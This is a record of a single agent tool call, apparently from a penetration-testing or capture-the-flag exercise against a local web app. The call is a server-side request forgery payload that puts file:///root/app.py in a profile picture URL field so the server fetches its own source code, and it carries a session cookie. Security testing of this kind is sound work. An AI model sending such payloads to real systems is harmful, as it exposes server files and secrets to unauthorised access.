# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, observe if file:///root/app.py is fetched successfully and saved as /static/uploads/app.py","directly_call_identifier":"ssrf_read_root_app_py","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VybmFtZSI6InRlc3QxIn0.asvlaA.QeI3dC2pk3RBUhv6DuTgzppk-wY","https":"auto","method":"POST","post-params":"first_name=Test\u0026last_name=User\u0026email=test1@example.com\u0026profile_picture_url=file:///root/app.py","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32807/profile"}}
```

